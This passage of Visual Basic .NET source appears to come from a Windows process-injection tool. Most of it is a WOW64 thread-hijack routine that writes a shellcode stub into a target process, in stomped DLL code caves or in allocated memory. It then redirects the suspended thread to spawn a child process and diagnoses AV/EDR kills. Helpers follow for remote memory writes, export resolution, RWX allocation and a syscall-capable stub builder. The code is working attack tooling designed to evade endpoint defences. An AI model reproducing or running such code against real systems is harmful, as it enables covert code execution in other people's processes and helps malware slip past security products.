            wowCtx = Marshal.AllocHGlobal(WOW64_CONTEXT_SIZE)
            Marshal.Copy(New Byte(WOW64_CONTEXT_SIZE - 1) {}, 0, wowCtx, WOW64_CONTEXT_SIZE)
            Marshal.WriteInt32(wowCtx, WOW64_CTX_FLAGS_OFF, CInt(WOW64_CONTEXT_FULL))

            If Not Wow64GetThreadContext(hThread, wowCtx) Then
                Return InjectionResult.Fail("Wow64GetThreadContext failed.", Marshal.GetLastWin32Error())
            End If

            origEIP = CUInt(Marshal.ReadInt32(wowCtx, WOW64_CTX_EIP_OFF))
            origESP = CUInt(Marshal.ReadInt32(wowCtx, WOW64_CTX_ESP_OFF))
            origECX = CUInt(Marshal.ReadInt32(wowCtx, WOW64_CTX_ECX_OFF))
            AppUtils.DebugLog("ThreadHijack", $"Original EIP=0x{origEIP:X}  ESP=0x{origESP:X}", debugAction)

            Dim newESP As UInteger = origESP - 4UI

            ' Rebuild stub with the real remoteStruct address baked in as imm32.
            Dim structAddr32 As UInteger = CUInt(remoteStruct.ToInt64() And &HFFFFFFFFL)
            stub = BuildCallStub32(argCount, CallingConvention32.Stdcall, hijackStructAddr:=structAddr32)

            ' Write stub to the chosen location (module stomp path retries up to 8
            ' caves on VirtualProtectEx STATUS_CONFLICTING_ADDRESSES; anonymous
            ' fallback if every cave is rejected — same policy as the x64 path).
            If isModuleStomp Then
                Dim stompOk As Boolean = False
                Dim nextSearch As Long = remoteBlob.ToInt64() + 1
                Dim stompAttempts As Integer = 0
                Do While Not stompOk AndAlso stompAttempts < 8
                    stompAttempts += 1
                    Dim stompOldProt As UInteger = 0
                    If VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READWRITE, stompOldProt) Then
                        Dim blobWritten As UInteger = 0
                        If Not WriteProcessMemory(hProcess, remoteBlob, stub, CUInt(stubLen), blobWritten) Then
                            Dim wOld As UInteger = 0
                            VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READ, wOld)
                            Return InjectionResult.Fail("WriteProcessMemory failed for stomped DLL stub.", Marshal.GetLastWin32Error())
                        End If
                        Dim flipOld As UInteger = 0
                        VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READ, flipOld)
                        AppUtils.DebugLog("ThreadHijack", $"Module stomp:stub written to cave @ 0x{remoteBlob.ToInt64():X} (attempt {stompAttempts})", debugAction)
                        stompOk = True
                        stompWritten = True
                    Else
                        Dim vpErr As Integer = Marshal.GetLastWin32Error()
                        AppUtils.DebugLog("ThreadHijack", $"Module stomp:cave @ 0x{remoteBlob.ToInt64():X} rejected by VirtualProtectEx (err={vpErr}) — trying next.", debugAction)
                        stompOriginalBytes = Nothing
                        Dim nextCave As IntPtr = FindModuleStompTarget(hProcess, stubLen, stompOriginalBytes, debugAction, nextSearch, low4GBOnly:=True)
                        If nextCave <> IntPtr.Zero Then
                            nextSearch = nextCave.ToInt64() + 1
                            remoteBlob = nextCave
                        Else
                            Exit Do
                        End If
                    End If
                Loop
                If Not stompOk Then
                    AppUtils.DebugLog("ThreadHijack", "Module stomp:no protectable cave found — falling back to anonymous allocation (AV may detect).", debugAction)
                    isModuleStomp = False
                    stompOriginalBytes = Nothing
                    remoteBlob = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(stubLen), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
                    If remoteBlob = IntPtr.Zero Then Return InjectionResult.Fail("VirtualAllocEx fallback failed for shellcode.", Marshal.GetLastWin32Error())
                End If
            End If

            If Not isModuleStomp Then
                Dim blobWritten As UInteger = 0
                If Not WriteProcessMemory(hProcess, remoteBlob, stub, CUInt(stubLen), blobWritten) Then
                    Return InjectionResult.Fail("WriteProcessMemory failed for shellcode.", Marshal.GetLastWin32Error())
                End If
            End If

            ' Build + write param struct.  Sentinel is a 4-byte pattern in retVal
            ' so we can detect completion by watching that DWORD alone.
            Const SENTINEL As UInteger = &H5EF75EF7UI
            Dim args() As UInteger = {
                CUInt(remoteExePath.ToInt64() And &HFFFFFFFFL),
                CUInt(remoteCmdLine.ToInt64() And &HFFFFFFFFL),
                0UI, 0UI, 0UI,
                dwCreationFlags,
                0UI, 0UI,
                CUInt(remoteSiAddr.ToInt64() And &HFFFFFFFFL),
                CUInt(remotePiAddr.ToInt64() And &HFFFFFFFFL)
            }
            Dim structData(structSize - 1) As Byte
            System.Buffer.BlockCopy(BitConverter.GetBytes(CUInt(funcAddr.ToInt64() And &HFFFFFFFFL)), 0, structData, 0, 4)
            System.Buffer.BlockCopy(BitConverter.GetBytes(CUInt(gleAddr.ToInt64() And &HFFFFFFFFL)), 0, structData, 4, 4)
            System.Buffer.BlockCopy(BitConverter.GetBytes(SENTINEL), 0, structData, 8, 4)
            ' [12] = lastError, left zero
            For i As Integer = 0 To argCount - 1
                System.Buffer.BlockCopy(BitConverter.GetBytes(args(i)), 0, structData, 16 + i * 4, 4)
            Next
            Dim structWritten As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteStruct, structData, CUInt(structSize), structWritten) Then
                Return InjectionResult.Fail("WriteProcessMemory failed for param struct.", Marshal.GetLastWin32Error())
            End If

            If Not isModuleStomp Then
                Dim oldProt As UInteger = 0
                If Not VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READ, oldProt) Then
                    Return InjectionResult.Fail(
                        "VirtualProtectEx RW→RX failed — Arbitrary Code Guard or another Exploit Guard policy " &
                        "is blocking dynamic code execution in the target process. Thread hijack cannot proceed.",
                        Marshal.GetLastWin32Error())
                End If
            End If
            AppUtils.DebugLog("ThreadHijack", $"Stub @ 0x{remoteBlob.ToInt64():X}  struct @ 0x{remoteStruct.ToInt64():X} [WOW64]", debugAction)

            ' ── Hijack: point the (already-suspended) thread at the stub ─────
            ' Write origEIP at [newESP] so the stub's final RET restores the thread.
            Dim origEIPBytes() As Byte = BitConverter.GetBytes(origEIP)
            If Not WriteProcessMemory(hProcess, New IntPtr(CLng(newESP)), origEIPBytes, 4UI, written) Then
                Return InjectionResult.Fail("WriteProcessMemory failed for return address.", Marshal.GetLastWin32Error())
            End If

            ' Struct pointer is baked into the stub as an imm32 — only EIP and ESP
            ' need to be redirected.
            Marshal.WriteInt32(wowCtx, WOW64_CTX_ESP_OFF, CInt(newESP))
            Marshal.WriteInt32(wowCtx, WOW64_CTX_EIP_OFF, CInt(remoteBlob.ToInt64() And &HFFFFFFFFL))

            If Not Wow64SetThreadContext(hThread, wowCtx) Then
                Return InjectionResult.Fail("Wow64SetThreadContext failed.", Marshal.GetLastWin32Error())
            End If

            contextHijacked = True
            ResumeThread(hThread)
            threadSuspended = False

            NtAlertThread(hThread)
            PostThreadMessage(targetTid, 0UI, IntPtr.Zero, IntPtr.Zero)

            AppUtils.DebugLog("ThreadHijack", "Thread hijacked and resumed (WOW64) — polling for stub completion...", debugAction)

            ' ── Poll for stub completion ─────────────────────────────────────
            Dim pollBuf(3) As Byte
            Dim pollRead As Integer = 0
            Dim sw = Diagnostics.Stopwatch.StartNew()
            Do
                Threading.Thread.Sleep(50)

                If WaitForSingleObject(hProcess, 0UI) = WAIT_OBJECT_0 Then
                    contextHijacked = False
                    Dim procExitCode As UInteger = 0
                    GetExitCodeProcess(hProcess, procExitCode)

                    ' Read retVal (struct+8) and progress beacon (struct+12).
                    Dim diagBuf(7) As Byte
                    Dim diagRead As Integer = 0
                    Rpm(hProcess, New IntPtr(remoteStruct.ToInt64() + 8), diagBuf, 8, diagRead)
                    Dim rpmErr As Integer = Marshal.GetLastWin32Error()
                    Dim retValAtDeath As UInteger = If(diagRead >= 4, BitConverter.ToUInt32(diagBuf, 0), SENTINEL)
                    Dim beaconAtDeath As UInteger = If(diagRead >= 8, BitConverter.ToUInt32(diagBuf, 4), 0UI)
                    Dim stubProgress As String
                    If diagRead < 4 Then
                        stubProgress = $"retVal unreadable (RPM returned {diagRead} bytes, err={rpmErr}) — struct may have been freed or process memory inaccessible"
                    ElseIf retValAtDeath <> SENTINEL Then
                        stubProgress = $"retVal=0x{retValAtDeath:X} — CreateProcessW returned before the process died"
                    ElseIf beaconAtDeath = &H20000001UI Then
                        stubProgress = "retVal still SENTINEL, beacon=0x20000001 — crash INSIDE CreateProcessW (stub reached CALL)"
                    ElseIf beaconAtDeath = &H10000001UI Then
                        stubProgress = "retVal still SENTINEL, beacon=0x10000001 — crash after prologue but BEFORE call (stack args / register load)"
                    ElseIf beaconAtDeath = 0 Then
                        stubProgress = $"retVal still SENTINEL, beacon=0 (RPM read {diagRead} bytes) — crash in PUSH EBP / PUSH ESI (invalid ESP?), OR RPM returned stale zeros"
                    Else
                        stubProgress = $"retVal still SENTINEL, beacon=0x{beaconAtDeath:X} — unexpected beacon value (GetLastError result?)"
                    End If

                    ' Post-mortem: try to read PROCESS_INFORMATION.  Windows may still
                    ' allow RPM briefly after exit while our handle is open.
                    Dim piPostMortem(piSize - 1) As Byte
                    Dim piPMRead As Integer = 0
                    Dim earlySpawnNote As String = ""
                    If Rpm(hProcess, remotePiAddr, piPostMortem, piSize, piPMRead) AndAlso piPMRead >= 12 Then
                        Dim childPidAtDeath As UInteger = BitConverter.ToUInt32(piPostMortem, 8)  ' PI+8 for x86
                        If childPidAtDeath <> 0 Then
                            earlySpawnNote = $" Child PID {childPidAtDeath} found in PROCESS_INFORMATION — spawn likely succeeded before parent died."
                            AppUtils.DebugLog("ThreadHijack", $"Post-mortem: child PID {childPidAtDeath} detected in PROCESS_INFORMATION.", debugAction)
                        End If
                    End If

                    Dim elapsed As Integer = CInt(sw.Elapsed.TotalMilliseconds)
                    Dim avHint As String =
                        If(elapsed > 500,
                           $"Elapsed {elapsed} ms and RPM err={rpmErr} — stub likely reached NtCreateUserProcess;" & vbCrLf &
                           "AV/EDR kernel callback may have killed the process." & vbCrLf &
                           "Try a benign payload (notepad.exe) to isolate.",
                           If(isModuleStomp,
                              "Module stomp active — AV likely hooking NtCreateUserProcess directly and terminating on detection.",
                              "AV/EDR likely killed it due to non-image-backed code execution."))
                    Return InjectionResult.Fail(
                        $"Target process terminated {elapsed} ms after resume (exit code 0x{procExitCode:X8})." & vbCrLf &
                        stubProgress & "." &
                        If(earlySpawnNote.Length > 0, vbCrLf & earlySpawnNote.TrimStart(), "") & vbCrLf &
                        avHint)
                End If

                Rpm(hProcess, New IntPtr(remoteStruct.ToInt64() + 8), pollBuf, 4, pollRead)
                If BitConverter.ToUInt32(pollBuf, 0) <> SENTINEL Then Exit Do
                If sw.Elapsed.TotalSeconds >= 15.0 Then
                    ' Suspend and check whether the stub actually started executing.
                    SuspendThread(hThread)
                    Dim stubStarted As Boolean = False
                    Dim chkCtx As IntPtr = Marshal.AllocHGlobal(WOW64_CONTEXT_SIZE)
                    Try
                        Marshal.Copy(New Byte(WOW64_CONTEXT_SIZE - 1) {}, 0, chkCtx, WOW64_CONTEXT_SIZE)
                        Marshal.WriteInt32(chkCtx, WOW64_CTX_FLAGS_OFF, CInt(WOW64_CONTEXT_FULL))
                        If Wow64GetThreadContext(hThread, chkCtx) Then
                            Dim curESP As UInteger = CUInt(Marshal.ReadInt32(chkCtx, WOW64_CTX_ESP_OFF))
                            Dim curEIP As UInteger = CUInt(Marshal.ReadInt32(chkCtx, WOW64_CTX_EIP_OFF))
                            ' Stub's first instruction is "push ebp" which moves ESP from newESP to newESP-4.
                            stubStarted = curESP < newESP
                            AppUtils.DebugLog("ThreadHijack", $"Timeout check: curEIP=0x{curEIP:X}  curESP=0x{curESP:X}  newESP=0x{newESP:X}  origESP=0x{origESP:X}  stubStarted={stubStarted}", debugAction)
                        End If
                    Finally
                        Marshal.FreeHGlobal(chkCtx)
                    End Try

                    If stubStarted Then
                        ResumeThread(hThread)
                        contextHijacked = False
                        Return InjectionResult.Fail("Thread hijack timed out while stub was mid-execution — context not restored to avoid corruption.")
                    Else
                        AppUtils.DebugLog("ThreadHijack", "Timed out — stub at entry (push ebp not yet executed); restoring original thread context.", debugAction)
                        Marshal.WriteInt32(wowCtx, WOW64_CTX_EIP_OFF, CInt(origEIP))
                        Marshal.WriteInt32(wowCtx, WOW64_CTX_ESP_OFF, CInt(origESP))
                        Marshal.WriteInt32(wowCtx, WOW64_CTX_ECX_OFF, CInt(origECX))
                        Wow64SetThreadContext(hThread, wowCtx)
                        ResumeThread(hThread)
                        contextHijacked = False
                        Return InjectionResult.Fail("Thread hijack timed out — stub did not execute within 15 s (thread may be in a non-alertable kernel wait).")
                    End If
                End If
            Loop

            contextHijacked = False  ' stub RETs naturally; context already restored

            Dim b4(3) As Byte
            Dim read As Integer = 0
            Rpm(hProcess, New IntPtr(remoteStruct.ToInt64() + 8), b4, 4, read)
            Dim retVal As UInteger = BitConverter.ToUInt32(b4, 0)
            Rpm(hProcess, New IntPtr(remoteStruct.ToInt64() + 12), b4, 4, read)
            Dim lastErr As UInteger = BitConverter.ToUInt32(b4, 0)
            AppUtils.DebugLog("ThreadHijack", $"CreateProcessW (WOW64 hijack): retVal={retVal} lastError={lastErr}", debugAction)

            If retVal = 0UI Then
                Dim errMsg As String = If(lastErr = 0UI,
                    "CreateProcessW returned FALSE with GetLastError=0 — likely blocked by an AV/EDR hook.",
                    "CreateProcessW returned FALSE in target process.")
                Return InjectionResult.Fail(errMsg, CInt(lastErr))
            End If

            Dim piBytes(piSize - 1) As Byte
            Rpm(hProcess, remotePiAddr, piBytes, piSize, read)
            Dim spawnedPid As UInteger = BitConverter.ToUInt32(piBytes, 8)  ' dwProcessId @ offset 8 in x86 PI

            Return New InjectionResult With {
                .Succeeded = True,
                .Message = $"EXE spawned via thread hijack (WOW64). Spawned PID: {spawnedPid}",
                .SpawnedProcessId = spawnedPid
            }
        Finally
            If threadSuspended Then ResumeThread(hThread)
            If wowCtx <> IntPtr.Zero Then Marshal.FreeHGlobal(wowCtx)
            If remoteBlob <> IntPtr.Zero Then
                If isModuleStomp Then
                    If stompWritten AndAlso stompOriginalBytes IsNot Nothing Then
                        Dim restOld As UInteger = 0
                        VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READWRITE, restOld)
                        Dim restWritten As UInteger = 0
                        WriteProcessMemory(hProcess, remoteBlob, stompOriginalBytes, CUInt(stubLen), restWritten)
                        VirtualProtectEx(hProcess, remoteBlob, CUInt(stubLen), PAGE_EXECUTE_READ, restOld)
                        AppUtils.DebugLog("ThreadHijack", $"Module stomp:original DLL bytes restored at 0x{remoteBlob.ToInt64():X}", debugAction)
                    End If
                Else
                    VirtualFreeEx(hProcess, remoteBlob, 0UI, MEM_RELEASE)
                End If
            End If
            If remoteStruct <> IntPtr.Zero Then VirtualFreeEx(hProcess, remoteStruct, 0UI, MEM_RELEASE)
            If remoteExtra <> IntPtr.Zero Then VirtualFreeEx(hProcess, remoteExtra, 0UI, MEM_RELEASE)
            CloseHandle(hThread)
            CloseHandle(hProcess)
        End Try
    End Function

    Public Function FreeRemoteMemory(hProcess As IntPtr, ptr As IntPtr) As Boolean
        Return VirtualFreeEx(hProcess, ptr, 0UI, MEM_RELEASE)
    End Function

    ' ── Remote module helpers ──────────────────────────────────────────────────
    ' Returns the base address of dllName as loaded in the target process.
    ' dllName may be a bare filename ("MyDll.dll") or a full path.
    ' preferBitness disambiguates the WOW64 case where two modules share a name.
    ' A WOW64 process has two ntdll.dll loaded: a 32-bit one at low address
    ' (SysWOW64\ntdll.dll) and a 64-bit one at high address (System32\ntdll.dll).
    ' Toolhelp32 returns both when we ask for "ntdll.dll", so a naive first-match
    ' return picks whichever the enumeration surfaces first.  Manual-map import
    ' resolution for a 32-bit payload has to prefer the 32-bit view, else it
    ' hands the payload a 64-bit VA that would #GP the WOW64 thread the moment
    ' it tries to call there.
    '   0  — any match (legacy behaviour: first hit wins)
    '   32 — prefer 32-bit modules (SysWOW64 path or base < 4 GB)
    '   64 — prefer 64-bit modules (System32 path or base >= 4 GB)
    ' Falls back to the first match if no candidate has the requested bitness.
    Private Function GetRemoteModuleBase(processId As Integer, dllName As String,
                                         Optional debugAction As Action(Of String) = Nothing,
                                         Optional preferBitness As Integer = 0) As IntPtr
        Dim matches = FindRemoteModuleMatches(processId, dllName)
        If matches Is Nothing OrElse matches.Count = 0 Then
            AppUtils.DebugLog("RemoteResolve", $"Module '{IO.Path.GetFileName(dllName)}' not found in PID {processId}. Is the DLL injected?", debugAction)
            Return IntPtr.Zero
        End If
        Dim chosen = PickPreferredBitness(matches, preferBitness)
        AppUtils.DebugLog(
            $"Found remote module '{IO.Path.GetFileName(dllName)}' at 0x{chosen.modBaseAddr.ToInt64():X}" &
            $" (from '{chosen.szExePath}')", debugAction)
        Return chosen.modBaseAddr
    End Function

    ' Returns the on-disk path of dllName as reported by the target process
    ' module list.  Same preferBitness rules as GetRemoteModuleBase — a 32-bit
    ' manual-map import resolution must open SysWOW64\ntdll.dll, not System32\.
    Private Function GetRemoteModulePath(processId As Integer, dllName As String,
                                         Optional debugAction As Action(Of String) = Nothing,
                                         Optional preferBitness As Integer = 0) As String
        Dim matches = FindRemoteModuleMatches(processId, dllName)
        If matches Is Nothing OrElse matches.Count = 0 Then Return String.Empty
        Return PickPreferredBitness(matches, preferBitness).szExePath
    End Function

    ' Enumerates every MODULEENTRY32 in the target whose file name matches
    ' dllName.  Returned as a list so the caller can disambiguate multiple
    ' hits.  In practice only ntdll.dll (and a couple of WOW64 transition
    ' DLLs) show up more than once in a WOW64 process; every other name
    ' produces exactly one entry.
    Private Function FindRemoteModuleMatches(processId As Integer, dllName As String) As List(Of MODULEENTRY32)
        Dim snapName As String = IO.Path.GetFileName(dllName)
        Dim snap As IntPtr = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE Or TH32CS_SNAPMODULE32, CUInt(processId))
        If snap = INVALID_HANDLE_VALUE Then Return New List(Of MODULEENTRY32)()
        Dim matches As New List(Of MODULEENTRY32)()
        Try
            Dim modentry As New MODULEENTRY32()
            modentry.dwSize = CUInt(Marshal.SizeOf(modentry))
            If Module32First(snap, modentry) Then
                Do
                    If IO.Path.GetFileName(modentry.szModule).Equals(snapName, StringComparison.OrdinalIgnoreCase) OrElse
                       IO.Path.GetFileName(modentry.szExePath).Equals(snapName, StringComparison.OrdinalIgnoreCase) Then
                        matches.Add(modentry)
                    End If
                Loop While Module32Next(snap, modentry)
            End If
        Finally
            CloseHandle(snap)
        End Try
        Return matches
    End Function

    ' Picks the entry whose bitness the caller asked for.  Path heuristics:
    ' `\SysWOW64\` = 32-bit, `\System32\` = 64-bit on this Windows.  Base
    ' address is the reliable fallback: 32-bit modules always live below
    ' the 4-GB line; native x64 modules with high-entropy ASLR land above.
    ' If no candidate matches the requested bitness, returns the first
    ' match — preserves legacy behaviour for callers who don't opt in.
    Private Function PickPreferredBitness(matches As List(Of MODULEENTRY32),
                                            preferBitness As Integer) As MODULEENTRY32
        If matches.Count = 1 OrElse preferBitness = 0 Then Return matches(0)
        For Each m In matches
            Dim path As String = If(m.szExePath, "")
            Dim is32Path As Boolean = path.IndexOf("\SysWOW64\", StringComparison.OrdinalIgnoreCase) >= 0
            Dim is64Path As Boolean = Not is32Path AndAlso
                                       path.IndexOf("\System32\", StringComparison.OrdinalIgnoreCase) >= 0
            Dim baseBelow4G As Boolean = m.modBaseAddr.ToInt64() < &H100000000L
            Dim looks32 As Boolean = is32Path OrElse (Not is64Path AndAlso baseBelow4G)
            Dim looks64 As Boolean = is64Path OrElse (Not is32Path AndAlso Not baseBelow4G)
            If preferBitness = 32 AndAlso looks32 Then Return m
            If preferBitness = 64 AndAlso looks64 Then Return m
        Next
        Return matches(0)
    End Function

    ' Resolves a function address in a remote process by:
    '   1. Locating the module base via Toolhelp32 (works cross-process).
    '   2. Parsing the export table from the on-disk DLL to obtain the RVA.
    '   3. Returning remoteBase + RVA.
    ' This avoids GetModuleHandle / GetProcAddress which only work in the
    ' calling process, not in the target process.
    '
    ' functionName may be a plain name ("malloc"), a mangled name ("?malloc@@..."),
    ' or an ordinal reference ("#42") for ordinal-only exports.
    Private Function GetRemoteFunctionAddress(processId As Integer, dllName As String,
                                              functionName As String,
                                              Optional debugAction As Action(Of String) = Nothing,
                                              Optional preferBitness As Integer = 0) As IntPtr
        Dim remoteBase As IntPtr = GetRemoteModuleBase(processId, dllName, debugAction, preferBitness)
        If remoteBase = IntPtr.Zero Then Return IntPtr.Zero

        Dim dllPath As String = GetRemoteModulePath(processId, dllName, debugAction, preferBitness)
        If String.IsNullOrEmpty(dllPath) OrElse Not IO.File.Exists(dllPath) Then
            AppUtils.DebugLog("RemoteResolve", $"Could not locate on-disk path for '{dllName}'.", debugAction)
            Return IntPtr.Zero
        End If

        Dim exports = GetDllExportedFunctions(dllPath, debugAction)

        ' Match by exact name first (handles both plain names and "#ordinal" lookups)
        Dim match As String = exports.FirstOrDefault(
            Function(e) e.StartsWith(functionName & ":", StringComparison.OrdinalIgnoreCase))

        If match Is Nothing Then
            AppUtils.DebugLog("RemoteResolve", $"Function '{functionName}' not found in export table of '{dllName}'.", debugAction)
            Return IntPtr.Zero
        End If

        ' Use IndexOf rather than Split so a function name that contains a colon
        ' (rare but possible in C++ mangled exports) doesn't produce a wrong slice.
        Dim rvaStr As String = match.Substring(match.IndexOf(":"c) + 1)  ' "0xRRRRRRRR"
        Dim rva As Long = Convert.ToInt64(rvaStr, 16)
        Dim funcAddr As New IntPtr(remoteBase.ToInt64() + rva)
        AppUtils.DebugLog("RemoteResolve", $"Resolved '{functionName}' → remote base 0x{remoteBase.ToInt64():X} + RVA 0x{rva:X} = 0x{funcAddr.ToInt64():X}", debugAction)
        Return funcAddr
    End Function

    ' Write a UTF-16 (wide) string to remote process memory.
    ' Use for LPCWSTR / LPWSTR parameters.
    Public Function WriteStringToRemoteProcess(hProcess As IntPtr, text As String,
                                               Optional debugAction As Action(Of String) = Nothing) As IntPtr
        Dim textBytes As Byte() = Encoding.Unicode.GetBytes(text & vbNullChar)
        Dim remoteAddr As IntPtr = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(textBytes.Length), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)

        If remoteAddr = IntPtr.Zero Then
            AppUtils.DebugLog("RemoteMem", $"WriteStringToRemoteProcess:VirtualAllocEx failed (Win32 error {Marshal.GetLastWin32Error()})", debugAction)
            Return IntPtr.Zero
        End If

        Dim bytesWritten As UInteger = 0
        If Not WriteProcessMemory(hProcess, remoteAddr, textBytes, CUInt(textBytes.Length), bytesWritten) Then
            AppUtils.DebugLog("RemoteMem", $"WriteStringToRemoteProcess:WriteProcessMemory failed (Win32 error {Marshal.GetLastWin32Error()})", debugAction)
            VirtualFreeEx(hProcess, remoteAddr, 0UI, MEM_RELEASE)
            Return IntPtr.Zero
        End If

        Return remoteAddr
    End Function

    ' Write an ANSI string to remote process memory.
    ' Use for LPCSTR / LPSTR / const char* parameters.
    ' Uses Encoding.ASCII (7-bit clean) rather than Encoding.Default (system
    ' codepage) so behaviour is locale-independent on all machines.
    Public Function WriteAnsiStringToRemoteProcess(hProcess As IntPtr, text As String,
                                                   Optional debugAction As Action(Of String) = Nothing) As IntPtr
        Dim textBytes As Byte() = System.Text.Encoding.ASCII.GetBytes(text & vbNullChar)
        Dim remoteAddr As IntPtr = VirtualAllocEx(hProcess, IntPtr.Zero, CUInt(textBytes.Length), MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)

        If remoteAddr = IntPtr.Zero Then
            AppUtils.DebugLog("RemoteMem", $"WriteAnsiStringToRemoteProcess:VirtualAllocEx failed (Win32 error {Marshal.GetLastWin32Error()})", debugAction)
            Return IntPtr.Zero
        End If

        Dim bytesWritten As UInteger = 0
        If Not WriteProcessMemory(hProcess, remoteAddr, textBytes, CUInt(textBytes.Length), bytesWritten) Then
            AppUtils.DebugLog("RemoteMem", $"WriteAnsiStringToRemoteProcess:WriteProcessMemory failed (Win32 error {Marshal.GetLastWin32Error()})", debugAction)
            VirtualFreeEx(hProcess, remoteAddr, 0UI, MEM_RELEASE)
            Return IntPtr.Zero
        End If

        Return remoteAddr
    End Function

    ' Opens the target process with full VM + thread creation rights.
    ' Exposed so callers (Form3) can open once and reuse across
    ' WriteStringToRemoteProcess + CallRemoteFunctionWithRawBytes.
    Public Function OpenProcessForWrite(processId As Integer) As IntPtr
        Return OpenProcess(
        PROCESS_CREATE_THREAD Or
        PROCESS_QUERY_INFORMATION Or
        PROCESS_VM_OPERATION Or
        PROCESS_VM_WRITE Or
        PROCESS_VM_READ,
        False, CUInt(processId))
    End Function

    ' Null-safe CloseHandle wrapper so Form3 doesn't need its own DllImport.
    Public Sub CloseProcessHandle(hProcess As IntPtr)
        If hProcess <> IntPtr.Zero Then
            CloseHandle(hProcess)
        End If
    End Sub

    ' Allocates memory in a remote process. Exposed so Form3 can write
    ' nested structs (UNICODE_STRING, OBJECT_ATTRIBUTES, etc.) without
    ' needing its own P/Invoke declarations.
    Public Function AllocRemoteMemory(hProcess As IntPtr, size As UInteger) As IntPtr
        Return VirtualAllocEx(hProcess, IntPtr.Zero, size, MEM_COMMIT Or MEM_RESERVE, PAGE_READWRITE)
    End Function

    ' Writes a byte buffer into a remote process at the given address.
    Public Function WriteRemoteMemory(hProcess As IntPtr,
                                      addr As IntPtr,
                                      data() As Byte,
                                      ByRef written As UInteger) As Boolean
        Return WriteProcessMemory(hProcess, addr, data, CUInt(data.Length), written)
    End Function

    ' ─────────────────────────────────────────────────────────────────────────
    ' Multi-argument remote function calling (x64 and x86 shellcode-based)
    ' ─────────────────────────────────────────────────────────────────────────

    ' Expose the private function-address resolver so Form3 can obtain a
    ' funcAddr once and reuse it without re-resolving on every call.
    Public Function GetRemoteFunctionAddr(processId As Integer,
                                          dllName As String,
                                          functionName As String,
                                          Optional debugAction As Action(Of String) = Nothing) As IntPtr
        Return GetRemoteFunctionAddress(processId, dllName, functionName, debugAction)
    End Function

    ' ── CFG helpers ───────────────────────────────────────────────────────────

    ' True if the target process has Control Flow Guard active.
    ' Uses ProcessControlFlowGuardPolicy (4) — available Win8.1+.
    Private Function IsProcessCfgEnabled(hProcess As IntPtr) As Boolean
        Const ProcessControlFlowGuardPolicy As Integer = 4
        Dim buf As IntPtr = Marshal.AllocHGlobal(4)
        Try
            If Not GetProcessMitigationPolicy(hProcess, ProcessControlFlowGuardPolicy, buf, 4UI) Then
                Return False
            End If
            Return (Marshal.ReadInt32(buf) And 1) <> 0  ' bit 0 = EnableControlFlowGuard
        Finally
            Marshal.FreeHGlobal(buf)
        End Try
    End Function

    ' PID-based, display-friendly wrapper around IsProcessCfgEnabled for the
    ' process list — opens its own (minimally-privileged) handle rather than
    ' requiring the caller to already have one. Returns "N/A" when the process
    ' can't be opened or the mitigation policy can't be queried, so an
    ' inaccessible process reads as "unknown" rather than a false "No".
    Public Function GetProcessCfgStatus(processId As Integer) As String
        Dim hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, False, CUInt(processId))
        If hProc = IntPtr.Zero Then Return "N/A"
        Try
            Const ProcessControlFlowGuardPolicy As Integer = 4
            Dim buf As IntPtr = Marshal.AllocHGlobal(4)
            Try
                If Not GetProcessMitigationPolicy(hProc, ProcessControlFlowGuardPolicy, buf, 4UI) Then
                    Return "N/A"
                End If
                Return If((Marshal.ReadInt32(buf) And 1) <> 0, "Yes", "No")
            Finally
                Marshal.FreeHGlobal(buf)
            End Try
        Finally
            CloseHandle(hProc)
        End Try
    End Function

    ' Read bytes from a remote process.  Returns Nothing on failure.
    Public Function ReadRemoteBytes(hProcess As IntPtr,
                                    addr As IntPtr,
                                    count As Integer,
                                    Optional debugAction As Action(Of String) = Nothing) As Byte()
        Dim buf(count - 1) As Byte
        Dim read As Integer = 0
        If Rpm(hProcess, addr, buf, count, read) Then
            Return buf
        End If
        AppUtils.DebugLog("RemoteMem", $"ReadRemoteBytes:ReadProcessMemory failed @ 0x{addr.ToInt64():X} count={count} err={Marshal.GetLastWin32Error()}", debugAction)
        Return Nothing
    End Function

    ' Allocate RWX (read/write/execute) memory in a remote process.
    ' Used exclusively for the shellcode stubs written by CallRemoteFunctionMultiArg.
    Public Function AllocRemoteExecutableMemory(hProcess As IntPtr,
                                                size As UInteger) As IntPtr
        Const PAGE_EXECUTE_READWRITE As UInteger = &H40UI
        Return VirtualAllocEx(hProcess, IntPtr.Zero, size,
                              MEM_COMMIT Or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
    End Function

    '===========================================================================
    ' x64 multi-arg shellcode stub v2 — with integrated GetLastError capture
    '
    ' Param struct layout at [RCX] on entry to the stub:
    '   [+00] funcAddr   QWORD  -> function to call
    '   [+08] gleAddr    QWORD  -> GetLastError addr (0 = skip)
    '   [+10] retVal     QWORD  written by stub: RAX from funcAddr
    '   [+18] lastError  QWORD  written by stub: EAX from GetLastError
    '   [+20] arg[0]     QWORD  -> RCX / XMM0
    '   [+28] arg[1]     QWORD  -> RDX / XMM1
    '   [+30] arg[2]     QWORD  -> R8  / XMM2
    '   [+38] arg[3]     QWORD  -> R9  / XMM3
    '   [+40] arg[4]     QWORD  -> [RSP+32]
    '   [+48] arg[5]     QWORD  -> [RSP+40]  ...
    '===========================================================================
    ' hijackStructAddr: when non-zero the struct pointer is baked into the stub as an
    ' absolute imm64 ("mov rbp, imm64") so no register needs to survive the kernel's
    ' SYSRET / Win32k exit path.  Pass 0 (default) for the CreateRemoteThread path where
    ' the struct pointer arrives normally in RCX as the thread's first argument.
    Private Function BuildCallStub64(argCount As Integer,
                                     Optional hijackStructAddr As Long = 0,
                                     Optional entryRspMod16Is0 As Boolean = False,
                                     Optional directSyscallSsn As Integer = -1,
                                     Optional indirectSyscallGadget As ULong = 0UL) As Byte()
        If argCount < 0 Then argCount = 0
